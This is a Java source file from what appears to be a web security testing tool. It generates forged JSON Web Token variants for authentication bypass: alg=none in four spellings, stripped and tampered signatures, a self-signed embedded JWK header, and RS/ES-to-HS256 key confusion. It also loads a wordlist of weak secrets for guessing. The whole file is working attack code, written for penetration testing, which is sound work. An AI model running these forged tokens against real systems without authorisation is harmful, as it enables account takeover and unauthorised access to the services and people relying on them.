package com.omniburp.jwt;

import com.fasterxml.jackson.databind.node.ArrayNode;
import com.fasterxml.jackson.databind.node.ObjectNode;
import com.omniburp.util.Json;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.nio.charset.StandardCharsets;
import java.security.KeyPair;
import java.security.KeyPairGenerator;
import java.util.ArrayList;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Set;

/** Ready-made forged variants of a token (the classic JWT attacks) and the built-in secret wordlist. */
public final class JwtAttacks {
    private static volatile List<String> secrets;

    private JwtAttacks() {}

    /** Built-in weak-secret wordlist (common defaults and tutorial secrets). */
    public static List<String> secrets() {
        if (secrets == null) {
            Set<String> s = new LinkedHashSet<>();
            try (InputStream in = JwtAttacks.class.getResourceAsStream("/wordlists/jwt-secrets.txt")) {
                if (in != null) {
                    BufferedReader r = new BufferedReader(new InputStreamReader(in, StandardCharsets.UTF_8));
                    String line;
                    while ((line = r.readLine()) != null) {
                        if (!line.isEmpty() && !line.startsWith("#")) s.add(line);
                    }
                }
            } catch (Exception ignored) {
                // fall through with what was read
            }
            secrets = List.copyOf(s);
        }
        return secrets;
    }

    /** Candidate words: built-in list plus optional user words (one per line). */
    public static List<String> candidates(String extra) {
        List<String> out = new ArrayList<>();
        if (extra != null) for (String w : extra.split("\\r?\\n")) if (!w.isBlank()) out.add(w.strip());
        out.addAll(secrets());
        return out;
    }

    /**
     * Builds attack variants of {@code token}: alg=none (4 spellings), stripped signature, embedded JWK
     * (self-signed RS256), and — when a public key is supplied — RS/ES→HS256 algorithm confusion.
     */
    public static ArrayNode variants(String token, String publicKeyPem) throws Exception {
        Jwt.Parts p = Jwt.parse(token);
        ArrayNode out = Json.arr();
        String payload = p.payloadB64();
        for (String none : new String[]{"none", "None", "NONE", "nOnE"}) {
            ObjectNode h = p.header().deepCopy();
            h.put("alg", none);
            add(out, "alg=" + none, Jwt.b64(Json.write(h)) + "." + payload + ".",
                    "Unsigned token. Accepted ⇒ the server trusts the alg header.");
        }
        add(out, "signature stripped", p.headerB64() + "." + payload + ".", "Original header, empty signature.");
        add(out, "signature tampered", p.headerB64() + "." + payload + "." + Jwt.b64(new byte[Math.max(16, decodedLen(p.signatureB64()))]),
                "Wrong signature. Accepted ⇒ the signature is not verified.");

        KeyPairGenerator g = KeyPairGenerator.getInstance("RSA");
        g.initialize(2048);
        KeyPair kp = g.generateKeyPair();
        ObjectNode h = p.header().deepCopy();
        h.put("alg", "RS256");
        h.set("jwk", JwtKeys.jwk(kp.getPublic(), "omniburp"));
        h.put("kid", "omniburp");
        String input = Jwt.b64(Json.write(h)) + "." + payload;
        java.security.Signature s = java.security.Signature.getInstance("SHA256withRSA");
        s.initSign(kp.getPrivate());
        s.update(input.getBytes(StandardCharsets.US_ASCII));
        add(out, "embedded JWK", input + "." + Jwt.b64(s.sign()), "Signed with a fresh RSA key published in the jwk header (CVE-2018-0114 style).");

        if (publicKeyPem != null && !publicKeyPem.isBlank()) {
            JwtKeys.publicKey(publicKeyPem); // validates
            String pemText = publicKeyPem.strip() + "\n";
            ObjectNode hh = p.header().deepCopy();
            hh.put("alg", "HS256");
            for (String[] v : new String[][]{{"key confusion (PEM + newline)", pemText}, {"key confusion (PEM)", pemText.strip()}}) {
                String in = Jwt.b64(Json.write(hh)) + "." + payload;
                byte[] mac = Jwt.hmac("HS256", v[1].getBytes(StandardCharsets.UTF_8), in.getBytes(StandardCharsets.US_ASCII));
                add(out, v[0], in + "." + Jwt.b64(mac), "HS256 signed with the server's public key as the HMAC secret.");
            }
        }
        return out;
    }

    private static int decodedLen(String b64) {
        byte[] b = com.omniburp.decode.Codecs.base64Decode(b64);
        return b == null ? 32 : b.length;
    }

    private static void add(ArrayNode out, String name, String token, String description) {
        out.addObject().put("name", name).put("token", token).put("description", description);
    }
}
